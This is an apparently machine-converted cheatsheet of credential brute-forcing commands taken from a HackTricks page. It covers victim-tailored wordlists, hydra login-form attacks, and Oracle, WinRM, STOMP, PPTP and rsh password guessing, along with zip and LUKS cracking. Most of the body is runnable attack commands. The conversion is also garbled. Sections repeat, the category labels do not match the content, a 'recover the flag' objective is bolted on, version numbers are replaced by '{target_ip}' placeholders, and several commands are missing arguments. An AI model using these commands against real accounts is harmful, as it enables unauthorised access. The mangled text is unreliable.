# Brute Force - CheatSheet

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2E28ED32D045CD97`
> Repository: shishirsub10/hacktricks
> Original path: generic-methodologies-and-resources/brute-force.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/generic-methodologies-and-resources/brute-force.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

Search in google for default credentials of the technology that is being used, or try these links: https://github.com/ihebski/DefaultCreds-cheat-sheet http://www.phenoelit.org/dpl/dpl.html http://www.vulnerabilityassessment.co.uk/passwordsC.htm https://192-168-1-1ip.mobi/default-router-passwords-list/ https://datarecovery.com/rd/default-passwords/ https://bizuns.com/default-passwords-list https://github.com/danielmiessler/SecLists/blob/master/Passwords/Default-Credentials/default-passwords.csv https://github.com/Dormidera/WordList-Compendium https://www.cirt.net/passwords http://www.passwordsdatabase.com/ https://many-passwords.github.io/ https://theinfocentric.com/

## Concept

Search in google for default credentials of the technology that is being used, or try these links: https://github.com/ihebski/DefaultCreds-cheat-sheet http://www.phenoelit.org/dpl/dpl.html http://www.vulnerabilityassessment.co.uk/passwordsC.htm https://192-168-1-1ip.mobi/default-router-passwords-list/ https://datarecovery.com/rd/default-passwords/ https://bizuns.com/default-passwords-list https://github.com/danielmiessler/SecLists/blob/master/Passwords/Default-Credentials/default-passwords.csv https://github.com/Dormidera/WordList-Compendium https://www.cirt.net/passwords http://www.passwordsdatabase.com/ https://many-passwords.github.io/ https://theinfocentric.com/

## Objective

Reproduce the documented solution for Brute Force - CheatSheet and recover the flag.

## Prerequisites

- Install: pip3 install cx_Oracle --upgrade; apt-get install libcompress-raw-lzma-perl; apt-get install pdfcrack

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- [CUPP](https://github.com/Mebus/cupp)
- [Wister](https://github.com/cycurity/wister)
- HTTP - Post Form
- OracleSQL

## Tools

nmap, wget, python, strings, file, hashcat, john, hydra, git, docker, crackmapexec, qpdf

## Phases

### analysis: [CUPP](https://github.com/Mebus/cupp)

Generate passwords based on your knowledge of the victim (names, dates...)

```bash
python3 cupp.py -h
```

### analysis: [Wister](https://github.com/cycurity/wister)

A wordlist generator tool, that allows you to supply a set of words, giving you the possibility to craft multiple variations from the given words, creating a unique and ideal wordlist to use regarding a specific target.

```bash
python3 wister.py -w jane doe 2022 summer madrid 1998 -c 1 2 3 4 5 -o wordlist.lst

 __          _______  _____ _______ ______ _____
 \ \        / /_   _|/ ____|__   __|  ____|  __ \
  \ \  /\  / /  | | | (___    | |  | |__  | |__) |
   \ \/  \/ /   | |  \___ \   | |  |  __| |  _  /
    \  /\  /   _| |_ ____) |  | |  | |____| | \ \
     \/  \/   |_____|_____/   |_|  |______|_|  \_\

      Version 1.0.3                    Cycurity

Generating wordlist...
[########################################] 100%
Generated 67885 lines.

Finished in 0.920s.
```

### analysis: HTTP - Post Form

For https you have to change from "http-post-form" to "https-post-form"

```bash
hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/password.lst domain.htb  http-post-form "/path/index.php:name=^USER^&password=<REDACTED_SECRET> name or password is incorrect" -V
# Use https-post-form mode for https
```

### analysis: OracleSQL

In order to use oracle\_login with patator you need to install: Offline OracleSQL hash bruteforce (versions {target_ip}, {target_ip}, {target_ip}, {target_ip}, and {target_ip}):

```bash
patator oracle_login sid= host= user=FILE0 password=<REDACTED_SECRET> 0=users-oracle.txt 1=pass-oracle.txt -x ignore:code=ORA-01017

./odat.py passwordguesser -s $SERVER -d $SID
./odat.py passwordguesser -s $MYSERVER -p $PORT --accounts-file accounts_multiple.txt

#msf1
msf> use admin/oracle/oracle_login
msf> set RHOSTS 
msf> set RPORT 1521
msf> set SID 

#msf2, this option uses nmap and it fails sometimes for some reason
msf> use scanner/oracle/oracle_login
msf> set RHOSTS 
msf> set RPORTS 1521
msf> set SID 

#for some reason nmap fails sometimes when executing this script
nmap --script oracle-brute -p 1521 --script-args oracle-brute.sid= 

legba oracle --target localhost:1521 --oracle-database SYSTEM --username admin --password data/passwords.txt
```

### analysis: OracleSQL (command 2)

In order to use oracle\_login with patator you need to install: Offline OracleSQL hash bruteforce (versions {target_ip}, {target_ip}, {target_ip}, {target_ip}, and {target_ip}):

```bash
pip3 install cx_Oracle --upgrade
```

### analysis: OracleSQL (command 3)

In order to use oracle\_login with patator you need to install: Offline OracleSQL hash bruteforce (versions {target_ip}, {target_ip}, {target_ip}, {target_ip}, and {target_ip}):

```bash
nmap -p1521 --script oracle-brute-stealth --script-args oracle-brute-stealth.sid=DB11g -n {target_ip}
```

### analysis: PPTP

You can download the .deb package to install from https://http.kali.org/pool/main/t/thc-pptp-bruter/

```bash
sudo dpkg -i thc-pptp-bruter*.deb #Install the package
cat rockyou.txt | thc-pptp-bruter –u
```

### analysis: Rsh

http://pentestmonkey.net/tools/misc/rsh-grind

```bash
hydra -L  rsh:// -v -V
```

### analysis: STOMP (ActiveMQ, RabbitMQ, HornetQ and OpenMQ)

The STOMP text protocol is a widely used messaging protocol that allows seamless communication and interaction with popular message queueing services such as RabbitMQ, ActiveMQ, HornetQ, and OpenMQ. It provides a standardized and efficient approach to exchange messages and perform various messaging operations.

```bash
legba stomp --target localhost:61613 --username admin --password data/passwords.txt
```

### analysis: Winrm

\ Use Trickest to easily build and automate workflows powered by the world's most advanced community tools.\ Get Access Today: {% embed url="https://trickest.com/?utm_source=hacktricks&utm_medium=banner&utm_campaign=ppc&utm_content=brute-force" %}

```bash
crackmapexec winrm  -d  -u usernames.txt -p passwords.txt
```

### exploitation: Known plaintext zip attack

You need to know the plaintext (or part of the plaintext) of a file contained inside the encrypted zip. You can check filenames and size of files contained inside an encrypted zip running: 7z l encrypted.zip\ Download bkcrack from the releases page.

```bash
# You need to create a zip file containing only the file that is inside the encrypted zip
zip plaintext.zip plaintext.file

./bkcrack -C  -c  -P  -p 
# Now wait, this should print a key such as 7b549874 ebc25ec5 7e465e18
# With that key you can create a new zip file with the content of encrypted.zip
# but with a different pass that you set (so you can decrypt it)
./bkcrack -C  -k 7b549874 ebc25ec5 7e465e18 -U unlocked.zip new_pwd
unzip unlocked.zip #User new_pwd as password
```

### analysis: Method 1

Install: https://github.com/glv2/bruteforce-luks

```bash
bruteforce-luks -f ./list.txt ./backup.img
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `generic-methodologies-and-resources/brute-force.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/generic-methodologies-and-resources/brute-force.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
